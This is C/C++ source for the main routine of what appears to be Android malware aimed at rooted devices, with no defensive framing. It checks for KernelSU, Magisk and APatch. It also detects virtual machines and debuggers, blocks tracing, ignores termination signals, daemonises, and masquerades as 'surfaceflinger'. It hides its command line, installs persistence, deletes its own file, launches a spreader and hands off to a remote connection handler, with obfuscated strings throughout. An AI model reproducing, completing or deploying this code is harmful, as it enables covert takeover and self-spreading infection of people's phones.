#include <sys/syscall.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/prctl.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/resource.h>
#include <string.h>
#include "../include/obfusheader.h"

extern "C" {
void HandleConnection(void);
void RunPersistence(const char *SelfPath);
void StartSpreader(const char *SelfPath);
}

int main(int Argc, char **Argv) {
	volatile int Rooted = 0;

	const char *Ksu = OBFSTR("/data/adb/ksu");
	if (syscall(SYS_faccessat, AT_FDCWD, Ksu, F_OK, 0) == 0) Rooted = 1;

	const char *Mag = OBFSTR("/data/adb/magisk");
	if (!Rooted && syscall(SYS_faccessat, AT_FDCWD, Mag, F_OK, 0) == 0) Rooted = 1;

	const char *Apa = OBFSTR("/data/adb/ap");
	if (!Rooted && syscall(SYS_faccessat, AT_FDCWD, Apa, F_OK, 0) == 0) Rooted = 1;

	if (!Rooted) _exit(1);

	if (IsVm()) _exit(1);
	if (CheckTraced()) _exit(1);
	PtraceBlock();

	struct sigaction Sa = {0};
	Sa.sa_handler = SIG_IGN;
	syscall(SYS_rt_sigaction, SIGHUP,  &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGINT,  &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGQUIT, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGTERM, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGPIPE, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGUSR1, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGUSR2, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGTSTP, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGTTIN, &Sa, NULL, 8);
	syscall(SYS_rt_sigaction, SIGTTOU, &Sa, NULL, 8);

	pid_t P1 = syscall(SYS_clone, SIGCHLD, 0);
	if (P1 < 0) _exit(1);
	if (P1 > 0) _exit(0);
	syscall(SYS_setsid);

	pid_t P2 = syscall(SYS_clone, SIGCHLD, 0);
	if (P2 < 0) _exit(1);
	if (P2 > 0) _exit(0);

	syscall(SYS_chdir, "/");

	struct rlimit Rl = {0};
	syscall(SYS_prlimit64, 0, RLIMIT_NOFILE, NULL, &Rl);
	int MaxFd = (int)Rl.rlim_cur;
	if (MaxFd <= 0 || MaxFd > 65535) MaxFd = 65535;
	for (int Fd = 0; Fd < MaxFd; Fd++)
		syscall(SYS_close, Fd);

	syscall(SYS_prctl, PR_SET_NAME, "surfaceflinger", 0, 0, 0);

	RenameProcComm();
	WipeCmdline();

	RunPersistence(Argv[0]);
	syscall(SYS_unlinkat, AT_FDCWD, Argv[0], 0);

	StartSpreader("/data/local/tmp/systemflingerdaemonmanager");
	HandleConnection();

	_exit(0);
	return 0;
}
